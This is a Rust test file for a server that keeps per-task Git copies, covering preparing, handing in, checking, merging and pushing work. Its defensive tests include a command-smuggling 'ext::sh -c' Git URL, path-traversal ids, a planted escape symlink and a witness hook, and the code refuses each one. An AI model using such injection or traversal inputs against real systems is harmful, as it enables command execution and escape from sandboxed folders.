//! Behaviour of task copies on local Git only: a temporary folder holds a local bare repository standing
//! for the department's remote and a separate clone standing for somebody else's work. No network.

use super::copies::{Place, Sent, Target};
use super::git::{Transports, git_copy};
use super::*;
use app_platform::storage::DEFAULT_QUOTA_BYTES;
use axum::body::{Body, to_bytes};
use axum::http::{Method, Request};
use sha2::{Digest, Sha256};
use std::path::Path as FsPath;
use std::process::Command;
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use tower::ServiceExt;

/// Git for setting up the scene (not the slice's runner): fixed identity, local transport allowed.
fn sh(dir: &FsPath, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args([
            "-c",
            "user.name=Tester",
            "-c",
            "user.email=tester@example.test",
            "-c",
            "init.defaultBranch=main",
            "-c",
            "protocol.file.allow=always",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "core.hooksPath=/dev/null",
        ])
        .args(args)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_TERMINAL_PROMPT", "0")
        .output()
        .expect("git runs");
    assert!(
        out.status.success(),
        "git {args:?} in {}: {}",
        dir.display(),
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn write(path: &FsPath, text: &str) {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    std::fs::write(path, text).unwrap();
}

fn commit(dir: &FsPath, file: &str, text: &str, message: &str) -> String {
    write(&dir.join(file), text);
    sh(dir, &["add", "-A"]);
    sh(dir, &["commit", "-q", "-m", message]);
    sh(dir, &["rev-parse", "HEAD"])
}

/// A temporary world in a folder the platform hands the slice: `remote.git` (the department's
/// repository), `other/` (somebody else's clone), and the copies root `root/` given to the place as a `Dir`.
struct World {
    scene: super::super::TempDir,
    dir: std::path::PathBuf,
    remote: std::path::PathBuf,
    other: std::path::PathBuf,
    place: Place,
    /// The address the tasks' repository has in the record: the folder of `remote.git`, or (`in_data`) an https
    /// one that the test's own git config sends to that folder.
    address: String,
}

impl World {
    fn new(name: &str) -> Self {
        let scene = super::super::resources().temp(name).unwrap();
        let dir = scene.path().to_path_buf();
        let remote = dir.join("remote.git");
        sh(&dir, &["init", "-q", "--bare", "remote.git"]);
        sh(&dir, &["clone", "-q", remote.to_str().unwrap(), "other"]);
        let other = dir.join("other");
        sh(&other, &["symbolic-ref", "HEAD", "refs/heads/main"]);
        commit(&other, "README.md", "shop\n", "start");
        commit(
            &other,
            ".gitignore",
            "node_modules/\nsecret.env\n",
            "ignore",
        );
        sh(&other, &["push", "-q", "origin", "main"]);
        let place = Place::open(
            scene.sub_create("root", 0o700).unwrap(),
            Transports::HttpsAndLocal,
        );
        Self {
            address: remote.to_string_lossy().into_owned(),
            scene,
            dir,
            remote,
            other,
            place,
        }
    }

    /// The same world with its copies where the server process keeps them (the grant `git` of this process:
    /// `<APP_DATA_DIR>/task-copies/git`), so that another process over the same data folder works on them. That
    /// process's place is the production one (https only): the repository is named by `address`, an https one,
    /// and the git config of the scene (`home`, which is this process's HOME) sends that address to `remote.git`.
    /// The config is written only into a HOME that is the scene given and a temporary folder of the same root as
    /// this world's, and only when it holds none: a call from anywhere else stops before it writes, so the real
    /// profile of whoever runs the test is never touched.
    fn in_data(name: &str, address: &str, home: &FsPath) -> Self {
        let scene = super::super::resources().temp(name).unwrap();
        let config = Self::config_file_of(
            home,
            scene.path(),
            &std::env::var_os("HOME").expect("HOME is set"),
        );
        let dir = scene.path().to_path_buf();
        let remote = dir.join("remote.git");
        sh(&dir, &["init", "-q", "--bare", "remote.git"]);
        sh(&dir, &["clone", "-q", remote.to_str().unwrap(), "other"]);
        let other = dir.join("other");
        sh(&other, &["symbolic-ref", "HEAD", "refs/heads/main"]);
        commit(&other, "README.md", "shop\n", "start");
        sh(&other, &["push", "-q", "origin", "main"]);
        let root = super::super::resources().dir(GIT_DIR).unwrap();
        let place = Place::open(root, Transports::HttpsAndLocal);
        use std::io::Write as _;
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&config)
            .unwrap_or_else(|e| panic!("the git config of the scene cannot be made new: {e}"))
            .write_all(
                format!(
                    "[url \"{}\"]\n\tinsteadOf = {address}\n",
                    remote.to_string_lossy()
                )
                .as_bytes(),
            )
            .unwrap();
        Self {
            address: address.to_owned(),
            scene,
            dir,
            remote,
            other,
            place,
        }
    }

    /// The git config of a scene, once it is certain that `home` is the HOME the process has (`env_home`, given
    /// by the caller: this function reads nothing of the environment and writes nothing) and a temporary folder
    /// beside `world` (the same root): panics otherwise.
    fn config_file_of(
        home: &FsPath,
        world: &FsPath,
        env_home: &std::ffi::OsStr,
    ) -> std::path::PathBuf {
        let real = |path: &FsPath| {
            path.canonicalize()
                .unwrap_or_else(|e| panic!("{path:?}: {e}"))
        };
        let (home, world) = (real(home), real(world));
        assert_eq!(
            real(FsPath::new(env_home)),
            home,
            "HOME is not the scene: the git config of a real profile is never written"
        );
        assert_eq!(
            home.parent(),
            world.parent(),
            "HOME is not a temporary folder of the root this world is in: nothing is written"
        );
        home.join(".gitconfig")
    }

    fn target(&self, task: &str) -> Target {
        Target {
            task_id: task.into(),
            department_id: "dept-1".into(),
            repository_id: "repo-1".into(),
            url: self.address.clone(),
            base: "main".into(),
            folder: "shop".into(),
        }
    }

    fn remote_main(&self) -> String {
        sh(&self.remote, &["rev-parse", "refs/heads/main"])
    }

    fn mirror_ref(&self, name: &str) -> String {
        sh(
            &self.place.root().join("mirrors/dept-1/shop.git"),
            &["rev-parse", name],
        )
    }
}

/// Decision B: the lane's hand-in after a turn: the task's branch of the agent's clone, bundled into a file
/// of the test, taken by the server at the clone's head. Returns that head.
fn hand_in(w: &World, target: &Target) -> String {
    let copy = w.place.root().join("copies").join(&target.task_id);
    let head = sh(&copy, &["rev-parse", "HEAD"]);
    let out = w.dir.join(format!("{}-{head}.bundle", target.task_id));
    let bundle = bundle_of(&copy, &out, &[target.branch().as_str()]);
    assert_eq!(w.place.accept(target, bundle, &head).unwrap(), head);
    head
}

/// A copy as an earlier version made it: a worktree of the mirror in the copy's place, on the task's
/// branch (`git worktree add`, absolute git dir). The task's mirror and branch are prepared first.
fn copy_made_before(w: &World, target: &Target) -> std::path::PathBuf {
    let (copy, _) = w.place.prepare(target).unwrap();
    std::fs::remove_dir_all(&copy).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    sh(
        &mirror,
        &[
            "worktree",
            "add",
            "-q",
            copy.to_str().unwrap(),
            &target.branch(),
        ],
    );
    assert!(copy.join(".git").is_file());
    copy
}

#[test]
fn each_task_works_in_its_own_copy_on_its_own_branch_from_the_base() {
    let w = World::new("own");
    let (one, base) = w.place.prepare(&w.target("t1")).unwrap();
    let (two, _) = w.place.prepare(&w.target("t2")).unwrap();
    assert_eq!(one, w.place.root().join("copies/t1"));
    assert_eq!(two, w.place.root().join("copies/t2"));
    assert_eq!(base, w.remote_main());
    assert_eq!(sh(&one, &["symbolic-ref", "--short", "HEAD"]), "task-t1");
    assert_eq!(sh(&two, &["symbolic-ref", "--short", "HEAD"]), "task-t2");
    assert_eq!(sh(&one, &["rev-parse", "HEAD"]), w.remote_main());
    assert!(one.join("README.md").is_file());
    // One mirror per department and folder, shared by its tasks: exactly one folder, and beside it only the
    // fingerprint of its config (G1b).
    let mut beside: Vec<(String, bool)> = std::fs::read_dir(w.place.root().join("mirrors/dept-1"))
        .unwrap()
        .map(|entry| {
            let entry = entry.unwrap();
            let name = entry.file_name().into_string().unwrap();
            (name, entry.file_type().unwrap().is_dir())
        })
        .collect();
    beside.sort();
    assert_eq!(
        beside,
        [
            ("shop.git".to_owned(), true),
            ("shop.git.config-sha256".to_owned(), false),
        ]
    );

    // Work started in a copy survives preparing it again and does not leak into the other copy.
    write(&one.join("draft.txt"), "half done\n");
    let (again, _) = w.place.prepare(&w.target("t1")).unwrap();
    assert_eq!(again, one);
    assert_eq!(
        std::fs::read_to_string(one.join("draft.txt")).unwrap(),
        "half done\n"
    );
    assert!(!two.join("draft.txt").exists());
    let status = w.place.status(&w.target("t1")).unwrap();
    assert!(status.present);
    assert_eq!(status.ahead, 0);
    // Decision B: the server never looks into the agent's clone; its work counts once handed in.
    assert!(status.uncommitted.is_empty(), "{:?}", status.uncommitted);
}

#[test]
fn reviewed_and_checked_work_is_integrated_into_the_base_and_sent_without_force() {
    let w = World::new("flow");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let start = w.remote_main();
    let head = commit(&copy, "src/cart.txt", "cart\n", "Add the cart");
    hand_in(&w, &t1);

    let review = w.place.review(&t1).unwrap();
    assert_eq!(review.commits.len(), 1);
    assert!(review.commits[0].ends_with("Add the cart"));
    assert!(review.files.iter().any(|f| f.contains("src/cart.txt")));

    // Integration needs a passed check of exactly the current work.
    let refused = w.place.integrate(&t1, None).unwrap_err();
    assert_eq!(refused.code, "check_required");
    let check = w.place.check(&t1).unwrap();
    assert!(check.passed, "{check:?}");
    assert_eq!(check.head, head);
    let later = commit(&copy, "src/cart.txt", "cart v2\n", "Polish the cart");
    hand_in(&w, &t1);
    assert_eq!(
        w.place.integrate(&t1, Some(&check)).unwrap_err().code,
        "check_required"
    );
    let check = w.place.check(&t1).unwrap();
    assert_eq!(check.head, later);

    let merged = w.place.integrate(&t1, Some(&check)).unwrap();
    assert_eq!(w.mirror_ref("refs/heads/main"), merged);
    assert_eq!(w.remote_main(), start, "integration alone sends nothing");
    assert_eq!(
        w.place.integrate(&t1, Some(&check)).unwrap_err().code,
        "already_integrated"
    );

    assert_eq!(w.place.send(&t1, &merged).unwrap(), Sent::Pushed);
    assert_eq!(w.remote_main(), merged);
    sh(&w.other, &["pull", "-q", "--ff-only", "origin", "main"]);
    assert_eq!(
        std::fs::read_to_string(w.other.join("src/cart.txt")).unwrap(),
        "cart v2\n"
    );
    assert_eq!(
        w.place.send(&t1, &merged).unwrap(),
        Sent::Already,
        "nothing new to send"
    );

    // Integrated work lets the copy go; its branch goes with it.
    w.place.remove(&t1).unwrap();
    assert!(!copy.exists());
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let branches = sh(&mirror, &["branch", "--list", "task-t1"]);
    assert!(branches.is_empty(), "{branches}");
}

#[test]
fn work_begun_before_another_task_was_merged_is_handed_in_checked_and_merged_beside_it() {
    let w = World::new("parallel");
    let (a, b) = (w.target("ta"), w.target("tb"));
    let (copy_a, _) = w.place.prepare(&a).unwrap();
    let (copy_b, _) = w.place.prepare(&b).unwrap();
    commit(&copy_a, "a.txt", "a\n", "A");
    commit(&copy_b, "b.txt", "b\n", "B");
    hand_in(&w, &a);
    let check = w.place.check(&a).unwrap();
    w.place.integrate(&a, Some(&check)).unwrap();

    hand_in(&w, &b);
    let check = w.place.check(&b).unwrap();
    assert!(check.passed, "{check:?}");
    let merged = w.place.integrate(&b, Some(&check)).unwrap();
    let files = sh(
        &w.place.root().join("mirrors/dept-1/shop.git"),
        &["ls-tree", "--name-only", &merged],
    );
    assert!(
        files.contains("a.txt") && files.contains("b.txt"),
        "{files}"
    );
}

#[test]
fn a_conflict_refuses_integration_and_changes_nothing() {
    let w = World::new("conflict");
    let (a, b) = (w.target("ta"), w.target("tb"));
    let (copy_a, _) = w.place.prepare(&a).unwrap();
    let (copy_b, _) = w.place.prepare(&b).unwrap();
    commit(&copy_a, "README.md", "shop by A\n", "A edits");
    let head_b = commit(&copy_b, "README.md", "shop by B\n", "B edits");
    hand_in(&w, &a);
    hand_in(&w, &b);
    let check_a = w.place.check(&a).unwrap();
    let check_b = w.place.check(&b).unwrap();
    assert!(check_a.passed && check_b.passed);
    let merged = w.place.integrate(&a, Some(&check_a)).unwrap();

    let refused = w.place.integrate(&b, Some(&check_b)).unwrap_err();
    assert_eq!(refused.code, "conflict");
    assert_eq!(refused.files, ["README.md"]);
    assert_eq!(
        w.mirror_ref("refs/heads/main"),
        merged,
        "the base is untouched"
    );
    assert_eq!(
        w.mirror_ref("refs/heads/task-tb"),
        head_b,
        "the task's branch is untouched"
    );
    assert_eq!(
        std::fs::read_to_string(copy_b.join("README.md")).unwrap(),
        "shop by B\n"
    );

    // The check now says why: the branch no longer merges into the base.
    let again = w.place.check(&b).unwrap();
    assert!(!again.passed);
    let merges = again.items.iter().find(|i| i.name == "merges").unwrap();
    assert!(!merges.ok && merges.detail.contains("README.md"));
}

/// feature.json: a copy with uncommitted, unintegrated or unrecoverable work is not removed. Decision B:
/// the agent's clone is proven clean only by reading it as data, never by Git in it: its HEAD on the
/// task's branch, that branch at the commit last taken from its bundle and no other ref, and every file
/// the bytes of that commit's tree (listed and read by Git on the mirror). Anything else keeps it, and
/// the refusal names what.
#[test]
fn a_copy_with_work_that_would_be_lost_is_kept_and_says_why() {
    let w = World::new("keep");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    let kept = |what: &str| -> Vec<String> {
        let refused = w.place.remove(&t).unwrap_err();
        assert_eq!(refused.code, "copy_has_work", "{what}: {}", refused.message);
        assert!(
            copy.join("README.md").is_file(),
            "{what}: the clone was removed"
        );
        refused.files
    };
    let mode = |path: &FsPath, bits: u32| {
        std::fs::set_permissions(
            path,
            <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(bits),
        )
        .unwrap();
    };

    // A tracked file changed (same size too), deleted, made executable, or swapped for a link.
    write(&copy.join("README.md"), "shoq\n");
    assert_eq!(kept("changed"), ["README.md"]);
    write(&copy.join("README.md"), "shop\n");
    std::fs::remove_file(copy.join(".gitignore")).unwrap();
    assert_eq!(kept("deleted"), [".gitignore"]);
    write(&copy.join(".gitignore"), "node_modules/\nsecret.env\n");
    mode(&copy.join("README.md"), 0o755);
    assert_eq!(kept("executable"), ["README.md"]);
    mode(&copy.join("README.md"), 0o644);
    std::fs::rename(copy.join("README.md"), w.dir.join("readme-aside")).unwrap();
    std::os::unix::fs::symlink(w.dir.join("readme-aside"), copy.join("README.md")).unwrap();
    assert_eq!(kept("a link for a file"), ["README.md"]);
    std::fs::remove_file(copy.join("README.md")).unwrap();
    std::fs::rename(w.dir.join("readme-aside"), copy.join("README.md")).unwrap();

    // Files the commit does not hold: untracked, ignored, a link.
    write(&copy.join("notes.txt"), "uncommitted\n");
    assert_eq!(kept("untracked"), ["notes.txt"]);
    std::fs::remove_file(copy.join("notes.txt")).unwrap();
    write(&copy.join("secret.env"), "KEY=1\n");
    write(&copy.join("node_modules/pkg/index.js"), "x\n");
    assert_eq!(
        kept("ignored"),
        ["secret.env"],
        "build output does not keep a copy"
    );
    std::fs::remove_file(copy.join("secret.env")).unwrap();
    std::os::unix::fs::symlink("/", copy.join("root-link")).unwrap();
    assert_eq!(kept("a link"), ["root-link"]);
    std::fs::remove_file(copy.join("root-link")).unwrap();

    // History the mirror lacks: a stash (its commit lives in the reflog too), packed-refs naming a commit
    // the mirror never got, a merge left half done, a commit never handed in. A ref at a commit the
    // mirror holds loses nothing.
    let head = sh(&copy, &["rev-parse", "HEAD"]);
    sh(&copy, &["update-ref", "refs/tags/v1", &head]);
    write(&copy.join("README.md"), "stashed\n");
    sh(&copy, &["stash", "-q"]);
    assert!(!kept("a stash").is_empty());
    sh(&copy, &["stash", "drop", "-q"]);
    let packed = copy.join(".git/packed-refs");
    write(
        &packed,
        &format!(
            "# pack-refs with: peeled fully-peeled sorted \n{} refs/heads/ghost\n",
            "1".repeat(40)
        ),
    );
    assert!(!kept("packed-refs naming a commit the mirror lacks").is_empty());
    std::fs::remove_file(&packed).unwrap();
    write(&copy.join(".git/MERGE_HEAD"), &format!("{head}\n"));
    assert!(!kept("a merge left half done").is_empty());
    std::fs::remove_file(copy.join(".git/MERGE_HEAD")).unwrap();
    // N1 (F65): ORIG_HEAD and AUTO_MERGE name commits too; one the mirror lacks is work.
    for name in ["ORIG_HEAD", "AUTO_MERGE"] {
        let file = copy.join(".git").join(name);
        write(&file, &format!("{}\n", "2".repeat(40)));
        assert_eq!(kept(name), [format!(".git/{name}")]);
        std::fs::remove_file(&file).unwrap();
    }
    commit(&copy, "feature.txt", "f\n", "Not handed in");
    kept("a commit not handed in");
    hand_in(&w, &t);
    assert_eq!(
        w.place.remove(&t).unwrap_err().code,
        "copy_has_work",
        "taken, not integrated"
    );
    assert!(copy.join("feature.txt").is_file(), "nothing was removed");
}

/// What comes back by itself keeps no clone: build output at the top (REBUILDABLE) and empty folders. A
/// clone of the commit last taken and integrated goes, as a folder, and its own config never runs.
#[test]
fn a_clone_holding_only_what_comes_back_by_itself_is_removed() {
    let w = World::new("keep-rebuildable");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    commit(&copy, "src/a.txt", "a\n", "Work");
    hand_in(&w, &t);
    let check = w.place.check(&t).unwrap();
    w.place.integrate(&t, Some(&check)).unwrap();
    write(&copy.join("node_modules/pkg/index.js"), "x\n");
    write(&copy.join("target/debug/out"), "xyz\n");
    std::fs::create_dir_all(copy.join("empty/inside")).unwrap();
    // R3: only at the top; deeper down it is work like any file.
    write(&copy.join("src/target/out"), "x\n");
    let refused = w.place.remove(&t).unwrap_err();
    assert_eq!(
        (refused.code, refused.files),
        ("copy_has_work", vec!["src/target/out".to_owned()])
    );
    std::fs::remove_dir_all(copy.join("src/target")).unwrap();
    // R4: what was let go is named.
    let removed = w.place.remove(&t).unwrap();
    let skipped: Vec<(&str, u64, u64)> = removed
        .skipped
        .iter()
        .map(|s| (s.dir.as_str(), s.files, s.bytes))
        .collect();
    assert_eq!(skipped, [("node_modules", 1, 2), ("target", 1, 4)]);
    assert!(!copy.exists());
}

/// R1, R2: build output is let go only as a real folder at the top, and only what the commit does not
/// hold: `target` as a link is work, and a file of the commit under `target/` is checked like any other.
#[test]
fn build_output_is_let_go_only_as_a_real_folder_and_only_untracked() {
    let w = World::new("keep-target");
    sh(&w.other, &["checkout", "-q", "main"]);
    commit(&w.other, "target/keep.txt", "kept\n", "A file under target");
    sh(&w.other, &["push", "-q", "origin", "main"]);
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    write(&copy.join("target/keep.txt"), "kepT\n");
    let refused = w.place.remove(&t).unwrap_err();
    assert_eq!(
        (refused.code, refused.files),
        ("copy_has_work", vec!["target/keep.txt".to_owned()])
    );
    write(&copy.join("target/keep.txt"), "kept\n");

    let t2 = w.target("t2");
    let (copy2, _) = w.place.prepare(&t2).unwrap();
    std::os::unix::fs::symlink(&w.dir, copy2.join("node_modules")).unwrap();
    let refused = w.place.remove(&t2).unwrap_err();
    assert_eq!(
        (refused.code, refused.files),
        ("copy_has_work", vec!["node_modules".to_owned()])
    );
    std::fs::remove_file(copy2.join("node_modules")).unwrap();
    write(&copy2.join("node_modules"), "a file\n");
    assert_eq!(
        w.place.remove(&t2).err().map(|r| r.code),
        Some("copy_has_work")
    );
    std::fs::remove_file(copy2.join("node_modules")).unwrap();

    write(&copy.join("target/new.bin"), "new\n");
    let removed = w.place.remove(&t).unwrap();
    assert_eq!(removed.skipped.len(), 1);
    assert_eq!(
        (removed.skipped[0].dir.as_str(), removed.skipped[0].files),
        ("target", 1)
    );
}

/// A clone that cannot be read whole is never taken for clean: `copy_unverifiable`, and it stays.
#[test]
fn a_clone_that_cannot_be_read_whole_is_kept_as_unverifiable() {
    let w = World::new("keep-unreadable");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    let closed = copy.join("README.md");
    std::fs::set_permissions(
        &closed,
        <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o000),
    )
    .unwrap();
    if std::fs::File::open(&closed).is_ok() {
        // Running as root: nothing on this machine is unreadable to the server.
        return;
    }
    let refused = w.place.remove(&t).unwrap_err();
    assert_eq!(refused.code, "copy_unverifiable", "{}", refused.message);
    assert!(copy.join(".git").is_dir(), "the clone was removed");
}

/// The base itself holds a link and a submodule (gitlink): a link pointing elsewhere is work; a gitlink
/// cannot be proven clean (`copy_unverifiable`); an index Git wrote in a form the server does not read
/// (version 4) cannot either. Put back, the clone goes.
#[test]
fn links_gitlinks_and_the_index_of_a_clone_are_proven_or_refused() {
    let w = World::new("keep-forms");
    sh(&w.other, &["checkout", "-q", "main"]);
    std::os::unix::fs::symlink("README.md", w.other.join("readme-link")).unwrap();
    sh(&w.other, &["add", "readme-link"]);
    sh(&w.other, &["commit", "-q", "-m", "A link"]);
    sh(&w.other, &["push", "-q", "origin", "main"]);
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    std::fs::remove_file(copy.join("readme-link")).unwrap();
    std::os::unix::fs::symlink(".gitignore", copy.join("readme-link")).unwrap();
    let refused = w.place.remove(&t).unwrap_err();
    assert_eq!(
        (refused.code, refused.files),
        ("copy_has_work", vec!["readme-link".to_owned()])
    );
    std::fs::remove_file(copy.join("readme-link")).unwrap();
    std::os::unix::fs::symlink("README.md", copy.join("readme-link")).unwrap();

    sh(&copy, &["update-index", "--index-version", "4"]);
    assert_eq!(
        w.place.remove(&t).err().map(|r| r.code),
        Some("copy_unverifiable")
    );
    sh(&copy, &["update-index", "--index-version", "2"]);
    w.place.remove(&t).unwrap();
    assert!(!copy.exists());

    let head = w.remote_main();
    sh(
        &w.other,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{head},sub"),
        ],
    );
    sh(&w.other, &["commit", "-q", "-m", "A submodule"]);
    sh(&w.other, &["push", "-q", "origin", "main"]);
    let t2 = w.target("t2");
    let (copy2, _) = w.place.prepare(&t2).unwrap();
    assert_eq!(
        w.place.remove(&t2).err().map(|r| r.code),
        Some("copy_unverifiable")
    );
    assert!(copy2.join(".git").is_dir());
}

/// The proof runs on the clone moved aside (`removing/<task>`) and is checked a second time before
/// anything goes: a file written between the two passes keeps the clone, back in its place.
#[test]
fn a_write_after_the_first_pass_keeps_the_clone() {
    let w = World::new("keep-race");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    let refused = w
        .place
        .remove_between(&t, |aside| {
            assert!(!copy.exists(), "the clone was not moved aside");
            write(&aside.join("late.txt"), "late\n");
        })
        .unwrap_err();
    assert_eq!(refused.code, "copy_has_work", "{}", refused.message);
    assert!(
        copy.join("late.txt").is_file(),
        "the clone is not back in its place"
    );
}

/// A copy made by an earlier version (a worktree of the mirror) is never removed by the server: the
/// owner moves it over by hand. Its `.git` must still be the server's line (else `unsafe_path`).
#[test]
fn a_copy_made_before_is_never_removed_by_the_server() {
    let w = World::new("keep-old");
    let t = w.target("t1");
    let copy = copy_made_before(&w, &t);
    let refused = w.place.remove(&t).unwrap_err();
    assert_eq!(refused.code, "copy_outdated", "{}", refused.message);
    assert!(copy.join("README.md").is_file());
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    assert_eq!(
        sh(&mirror, &["rev-parse", "refs/heads/task-t1"]),
        w.remote_main()
    );
}

#[test]
fn sending_never_overwrites_newer_work_on_the_remote() {
    let w = World::new("moved");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    commit(&copy, "a.txt", "a\n", "Task work");
    hand_in(&w, &t);
    let check = w.place.check(&t).unwrap();
    let merged = w.place.integrate(&t, Some(&check)).unwrap();

    // Somebody else sends to the same base meanwhile.
    let theirs = commit(&w.other, "b.txt", "b\n", "Their work");
    sh(&w.other, &["push", "-q", "origin", "main"]);
    let refused = w.place.send(&t, &merged).unwrap_err();
    assert_eq!(refused.code, "remote_moved");
    assert_eq!(w.remote_main(), theirs, "their work stays");

    // F07: only the task's own merge commit is ever sent, and only on top of the remote. Preparing again brings
    // their work into the base of the mirror, but the merge that was checked cannot go on top of it: the task
    // is integrated again on the base as it is (a new merge, a new round), and that merge keeps both.
    w.place.prepare(&t).unwrap();
    assert_eq!(w.place.send(&t, &merged).unwrap_err().code, "remote_moved");
    assert_eq!(w.remote_main(), theirs, "their work stays");
    let again = w.place.integrate_again(&t, Some(&check), &merged).unwrap();
    assert_eq!(w.place.send(&t, &again).unwrap(), Sent::Pushed);
    assert_eq!(w.remote_main(), again);
    sh(&w.other, &["pull", "-q", "--ff-only", "origin", "main"]);
    assert!(w.other.join("a.txt").is_file() && w.other.join("b.txt").is_file());
}

#[test]
fn a_base_with_a_lock_ending_segment_is_not_a_plain_branch() {
    let w = World::new("lock-base");
    let mut bad = w.target("t1");
    bad.base = "a.lock/b".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "invalid_branch");
}

#[test]
fn paths_come_only_from_checked_ids_inside_the_root_and_hooks_never_run() {
    let w = World::new("paths");
    let mut bad = w.target("../escape");
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "unsafe_path");
    bad = w.target("t1");
    bad.folder = "..".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "unsafe_path");
    bad = w.target("t1");
    bad.department_id = "a/b".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "unsafe_path");
    bad = w.target("t1");
    bad.base = "main..x".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "invalid_branch");
    bad = w.target("t1");
    bad.url = "http://example.test/acme/shop.git".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "invalid_url");
    bad.url = "ext::sh -c touch% /tmp/pwned".into();
    assert_eq!(w.place.prepare(&bad).unwrap_err().code, "invalid_url");
    // Production reaches https remotes only: a local path is not an address there.
    let https_only = Place::open(
        w.scene.sub_create("prod-root", 0o700).unwrap(),
        Transports::Https,
    );
    assert_eq!(
        https_only.prepare(&w.target("t1")).unwrap_err().code,
        "invalid_url"
    );

    // A link planted where a copy goes is refused, and what it points to is untouched.
    let outside = w.dir.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(w.place.root().join("copies")).unwrap();
    std::os::unix::fs::symlink(&outside, w.place.root().join("copies/t9")).unwrap();
    assert_eq!(
        w.place.prepare(&w.target("t9")).unwrap_err().code,
        "unsafe_path"
    );
    assert_eq!(std::fs::read_dir(&outside).unwrap().count(), 0);

    // Hooks of the mirror never run.
    w.place.prepare(&w.target("t1")).unwrap();
    let hook = w
        .place
        .root()
        .join("mirrors/dept-1/shop.git/hooks/post-checkout");
    let witness = w.dir.join("hook-ran");
    write(&hook, &format!("#!/bin/sh\ntouch {}\n", witness.display()));
    std::fs::set_permissions(
        &hook,
        <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o755),
    )
    .unwrap();
    w.place.prepare(&w.target("t2")).unwrap();
    assert!(!witness.exists(), "a repository hook ran");
}

#[test]
fn credentials_in_git_output_are_masked() {
    assert_eq!(
        git::mask("fatal: unable to access 'https://bob:ghp_123@github.com/acme/shop.git/'"),
        "fatal: unable to access 'https://…@github.com/acme/shop.git/'"
    );
    assert_eq!(
        git::mask("https://github.com/acme"),
        "https://github.com/acme"
    );
}

#[test]
fn a_task_names_its_repository_and_the_department_must_allow_it() {
    let board = json!({ "items": [
        { "id": "t1", "repository": { "departmentId": "dept-1", "repositoryId": "repo-1" } },
        { "id": "t2" }
    ] });
    assert_eq!(
        target::binding(&board, "t1").unwrap(),
        ("dept-1".to_owned(), "repo-1".to_owned())
    );
    assert_eq!(
        target::binding(&board, "t2").unwrap_err().code,
        "no_repository"
    );
    assert_eq!(target::binding(&board, "t3").unwrap_err().code, "no_task");
    let allowed = json!({ "outcome": "allowed", "repository": {
        "id": "repo-1", "name": "Shop", "url": "https://github.com/acme/shop.git", "branch": "main", "folder": "shop"
    } });
    let t = target::target("t1", "dept-1", &allowed).unwrap();
    assert_eq!(
        (t.url.as_str(), t.base.as_str(), t.folder.as_str()),
        ("https://github.com/acme/shop.git", "main", "shop")
    );
    let refused = json!({ "outcome": "refused", "reason": "not_allowed" });
    assert_eq!(
        target::target("t1", "dept-1", &refused).unwrap_err().code,
        "not_allowed"
    );
}

// ── HTTP: only the local owner, one explicit step at a time ──────────────────────────────────

struct Rig {
    world: World,
    /// The dependencies the router was made with (a test runs a step of its own through them).
    deps: Deps,
    app: Router,
    target: Arc<Mutex<Option<Target>>>,
    /// What assignments answers to `review_state` (F91).
    review: Arc<Mutex<Value>>,
    /// What `review_state` was last asked (F91, the packet of the head).
    asked: Arc<Mutex<Value>>,
    /// F07: what was told to assignments (`integration`), in order, and what it answers.
    told: Arc<Mutex<Vec<Value>>>,
    told_answer: Arc<Mutex<Value>>,
    /// F07 (97): whether the project's checks count as confirmed (nothing confirms them in the delivery).
    confirmed: Arc<std::sync::atomic::AtomicBool>,
    /// When set, only these tasks' checks count as confirmed (the flag above must be on as well).
    confirmed_only: Arc<Mutex<Option<Vec<String>>>>,
    /// When set, the confirmation is the delivered receipt of the record, as in the delivery (`delivered`).
    real_confirm: Arc<std::sync::atomic::AtomicBool>,
    /// The rules of the project's checks the department gives now (None: it gives none).
    rules: Arc<Mutex<Option<CheckRule>>>,
    /// How many times the rules were asked for, and whether any ask came while STEP_LOCK was held.
    rules_asked: Arc<AtomicUsize>,
    /// The store's quota in bytes: a test sets it low to make a write fail after a step has done its work.
    quota: Arc<AtomicU64>,
    rules_under_lock: Arc<std::sync::atomic::AtomicBool>,
    /// Further tasks the board gives a repository: their targets, besides `target`.
    others: Arc<Mutex<Vec<Target>>>,
    /// F07 (the machines): the crew document as it is now (None: it cannot be had); by default one local agent
    /// and one person. How many times it was asked for, and whether any ask came while STEP_LOCK was held.
    crew: Arc<Mutex<Option<CrewSnapshot>>>,
    crew_asked: Arc<AtomicUsize>,
    crew_under_lock: Arc<std::sync::atomic::AtomicBool>,
}

/// F07 (the machines): a crew document of the platform's form (`documents::CrewSnapshot`): the members given as
/// `(id, kind, machine)`, `machine` being "" for an agent of this installation or the 64-hex id of a paired one.
/// Every agent has a subscription of its own, enabled, with a valid profile.
